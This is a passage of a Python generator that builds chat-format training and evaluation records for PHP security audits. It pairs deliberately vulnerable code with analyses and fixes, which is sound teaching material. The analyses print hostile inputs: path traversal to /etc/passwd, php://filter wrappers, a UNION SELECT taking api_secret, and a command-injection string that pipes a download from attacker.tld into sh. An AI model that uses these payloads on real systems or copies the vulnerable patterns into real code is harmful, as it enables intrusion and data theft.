                "        $decoded = base64_decode(${var});\n"
                "        return unserialize($decoded);\n"
                "    }}\n"
                "}}"
            ),
            "analysis": (
                "Passing user-controlled data `${var}` to PHP's `unserialize()` allows an attacker to instantiate arbitrary classes defined in the application "
                "and trigger magic methods (`__wakeup()`, `__destruct()`, `__toString()`). Using POP (Property-Oriented Programming) gadget chains (e.g. Monolog/Guzzle), "
                "this leads directly to Remote Code Execution (RCE)."
            ),
            "remediation": (
                "Replace `unserialize()` with `json_decode($json, true)` protected by an HMAC-SHA256 signature verified with `hash_equals()`."
            ),
            "good_code": (
                "<?php\n"
                "class {cls} {{\n"
                "    public function {fn}(string ${var}, string $signature, string $secretKey): array {{\n"
                "        $expected = hash_hmac('sha256', ${var}, $secretKey);\n"
                "        if (!hash_equals($expected, $signature)) {{\n"
                "            throw new RuntimeException('Invalid payload signature');\n"
                "        }}\n"
                "        $data = json_decode(base64_decode(${var}, true), true, 16, JSON_THROW_ON_ERROR);\n"
                "        return is_array($data) ? $data : [];\n"
                "    }}\n"
                "}}"
            ),
        },
        {
            "lang": "php",
            "lang_label": "PHP",
            "vuln": "Local & Remote File Inclusion (LFI / RFI) via Dynamic `include`",
            "cwe": "CWE-98 (Improper Control of Filename for Include/Require Statement in PHP Program) / CWE-22",
            "severity": "Critical (CVSS 9.8)",
            "bad_code": (
                "<?php\n"
                "class {cls} {{\n"
                "    public function {fn}() {{\n"
                "        ${var} = $_GET['view'] ?? 'index';\n"
                "        include(__DIR__ . '/views/' . ${var} . '.php');\n"
                "    }}\n"
                "}}"
            ),
            "analysis": (
                "Concatenating unvalidated input `$_GET['view']` directly into `include()` allows an attacker to traverse directories (`../../../../etc/passwd`) "
                "or abuse PHP stream wrappers (`php://filter/convert.base64-encode/resource=../config/database` or `php://input`) to disclose source code and execute arbitrary PHP."
            ),
            "remediation": (
                "Map allowed view identifiers against a strict, hardcoded associative array allowlist and reject all unknown keys."
            ),
            "good_code": (
                "<?php\n"
                "class {cls} {{\n"
                "    private const ALLOWED_VIEWS = [\n"
                "        'index'  => __DIR__ . '/views/index.php',\n"
                "        'status' => __DIR__ . '/views/status.php',\n"
                "        'audit'  => __DIR__ . '/views/audit.php',\n"
                "    ];\n\n"
                "    public function {fn}(): void {{\n"
                "        ${var} = (string)($_GET['view'] ?? 'index');\n"
                "        if (!array_key_exists(${var}, self::ALLOWED_VIEWS)) {{\n"
                "            http_response_code(404);\n"
                "            exit('View not found');\n"
                "        }}\n"
                "        require self::ALLOWED_VIEWS[${var}];\n"
                "    }}\n"
                "}}"
            ),
        },
        {
            "lang": "php",
            "lang_label": "PHP",
            "vuln": "SQL Injection in `mysqli_query` via Unescaped String Interpolation",
            "cwe": "CWE-89 (Improper Neutralization of Special Elements used in an SQL Command)",
            "severity": "Critical (CVSS 9.8)",
            "bad_code": (
                "<?php\n"
                "class {cls} {{\n"
                "    public function {fn}(mysqli $db, string ${var}) {{\n"
                "        $sql = \"SELECT * FROM {tbl} WHERE {col} = '\" . ${var} . \"'\";\n"
                "        return mysqli_query($db, $sql);\n"
                "    }}\n"
                "}}"
            ),
            "analysis": (
                "Interpolating `${var}` directly into the SQL string passed to `mysqli_query()` allows an attacker to inject arbitrary SQL syntax "
                "(e.g., `' UNION SELECT 1, api_secret FROM credentials --`), compromising the entire database."
            ),
            "remediation": (
                "Use PDO or MySQLi prepared statements with bound parameters (`prepare()` + `bind_param()` / `execute()`)."
            ),
            "good_code": (
                "<?php\n"
                "class {cls} {{\n"
                "    public function {fn}(PDO $pdo, string ${var}): array {{\n"
                "        $stmt = $pdo->prepare('SELECT * FROM {tbl} WHERE {col} = :{col}');\n"
                "        $stmt->execute(['{col}' => ${var}]);\n"
                "        return $stmt->fetchAll(PDO::FETCH_ASSOC);\n"
                "    }}\n"
                "}}"
            ),
        },
        {
            "lang": "php",
            "lang_label": "PHP",
            "vuln": "Loose Type Juggling & Magic Hash Authentication Bypass (`CWE-697`)",
            "cwe": "CWE-697 (Incorrect Comparison) / CWE-287 (Improper Authentication)",
            "severity": "High (CVSS 8.8)",
            "bad_code": (
                "<?php\n"
                "class {cls} {{\n"
                "    public function {fn}(string ${var}, string $storedToken): bool {{\n"
                "        return md5(${var}) == $storedToken;\n"
                "    }}\n"
                "}}"
            ),
            "analysis": (
                "Using PHP's loose equality operator (`==`) to compare hash strings triggers numeric type coercion whenever both strings match scientific notation "
                "`0e[0-9]+` (e.g., `md5('240610708') === '0e462097431906509019562988736854'`). PHP evaluates both sides as float `0.0 == 0.0`, allowing an attacker "
                "to bypass authentication without knowing the secret."
            ),
            "remediation": (
                "Replace MD5 and loose `==` with `password_hash(..., PASSWORD_ARGON2ID)` / `password_verify()`, or use `hash_equals()` for constant-time strict token comparison."
            ),
            "good_code": (
                "<?php\n"
                "class {cls} {{\n"
                "    public function {fn}(string ${var}, string $expectedTokenHash): bool {{\n"
                "        $computed = hash('sha256', ${var});\n"
                "        return hash_equals($expectedTokenHash, $computed);\n"
                "    }}\n"
                "}}"
            ),
        },
        {
            "lang": "php",
            "lang_label": "PHP",
            "vuln": "OS Command & Code Injection via `system()` / `passthru()` / `eval()`",
            "cwe": "CWE-78 (OS Command Injection) / CWE-94 (Improper Control of Generation of Code)",
            "severity": "Critical (CVSS 9.8)",
            "bad_code": (
                "<?php\n"
                "class {cls} {{\n"
                "    public function {fn}(string ${var}) {{\n"
                "        return shell_exec(\"whois \" . ${var});\n"
                "    }}\n"
                "}}"
            ),
            "analysis": (
                "Passing unvalidated user input `${var}` directly into `shell_exec(\"whois \" . ${var})` allows an attacker to append shell command separators "
                "such as `example.com; cat /etc/passwd` or `example.com | curl https://attacker.tld/shell.sh | sh`, resulting in full server compromise."
            ),
            "remediation": (
                "Validate input strictly against a domain/hostname allowlist or `filter_var(..., FILTER_VALIDATE_DOMAIN, FILTER_FLAG_HOSTNAME)` and escape arguments with `escapeshellarg()`."
            ),
            "good_code": (
                "<?php\n"
                "class {cls} {{\n"
                "    public function {fn}(string ${var}): string {{\n"
                "        if (!filter_var(${var}, FILTER_VALIDATE_DOMAIN, FILTER_FLAG_HOSTNAME)) {{\n"
                "            throw new InvalidArgumentException('Invalid domain name');\n"
                "        }}\n"
                "        $safeArg = escapeshellarg(${var});\n"
                "        return (string)shell_exec('whois -- ' . $safeArg);\n"
                "    }}\n"
                "}}"
            ),
        },
        {
            "lang": "php",
            "lang_label": "PHP",
            "is_secure": True,
            "code": (
                "<?php\n"
                "class {cls} {{\n"
                "    public function {fn}(string ${var}, string $passwordHash): bool {{\n"
                "        if (strlen(${var}) > 72 || ${var} === '') {{\n"
                "            return false;\n"
                "        }}\n"
                "        return password_verify(${var}, $passwordHash);\n"
                "    }}\n"
                "}}"
            ),
            "secure_notes": (
                "1. **Password DoS Protection**: Enforces a maximum input length before hashing to prevent CPU exhaustion attacks.\n"
                "2. **Timing-Safe Verification**: Uses PHP's native `password_verify()`, which performs a constant-time comparison against Argon2id/bcrypt hashes."
            ),
        },
    ]


def build_record(template, domain, opener):
    lang = template["lang"]
    lang_label = template["lang_label"]
    fmt = {**domain, "lang": lang_label}
    prompt_intro = opener.format(**fmt)

    if template.get("is_secure"):
        code_block = template["code"].format(**fmt)
        user_msg = f"{prompt_intro}\n\n```{lang}\n{code_block}\n```"
        assistant_msg = (
            "### Security Audit Report\n\n"
            "- **Status**: Secure / No Critical Vulnerabilities Found\n"
            "- **Verification**: Clean\n\n"
            "#### Findings & Analysis\n"
            f"{template['secure_notes'].format(**fmt)}"
        )
    else:
        bad_code = template["bad_code"].format(**fmt)
        good_code = template["good_code"].format(**fmt)
        user_msg = f"{prompt_intro}\n\n```{lang}\n{bad_code}\n```"
        assistant_msg = (
            "### Security Audit Report\n\n"
            f"- **Vulnerability**: {template['vuln']}\n"
            f"- **CWE**: {template['cwe']}\n"
            f"- **Severity**: {template['severity']}\n\n"
            "#### Exploit Vector Analysis\n"
            f"{template['analysis'].format(**fmt)}\n\n"
            "#### Secure Remediation\n"
            f"{template['remediation'].format(**fmt)}\n\n"
            f"```{lang}\n{good_code}\n```"
        )

    return {
        "messages": [
            {"role": "system", "content": SYSTEM_PROMPT},
            {"role": "user", "content": user_msg},
            {"role": "assistant", "content": assistant_msg},
        ]
    }


def main():
    dataset_dir = os.path.dirname(os.path.abspath(__file__))
    base_train_path = os.path.join(dataset_dir, "train_dataset.jsonl")
    multi_train_path = os.path.join(dataset_dir, "train_dataset_multilingual.jsonl")
    multi_eval_path = os.path.join(dataset_dir, "eval_dataset_multilingual.jsonl")

    train_records = []
    eval_records = []

    if os.path.exists(base_train_path):
        with open(base_train_path, "r", encoding="utf-8") as f:
            for line in f:
                if line.strip():
                    train_records.append(json.loads(line))

    templates = get_templates()
    for t_idx, tmpl in enumerate(templates):
        for d_idx, dom in enumerate(DOMAINS):
            for o_idx, opener in enumerate(PROMPT_OPENERS):
                rec = build_record(tmpl, dom, opener)
                # Hold out 1 opener per (template, domain) for evaluation (24 * 15 = 360 eval, 3240+ train)
                if o_idx == 9 and d_idx < 10:
                    eval_records.append(rec)
                else:
                    train_records.append(rec)

    with open(multi_train_path, "w", encoding="utf-8") as f:
        for rec in train_records:
            f.write(json.dumps(rec, ensure_ascii=False) + "\n")

    with open(multi_eval_path, "w", encoding="utf-8") as f:
        for rec in eval_records:
            f.write(json.dumps(rec, ensure_ascii=False) + "\n")

    print(f"Generated {len(train_records)} training records -> {multi_train_path}")
    print(f"Generated {len(eval_records)} evaluation records -> {multi_eval_path}")


if __name__ == "__main__":
    main()
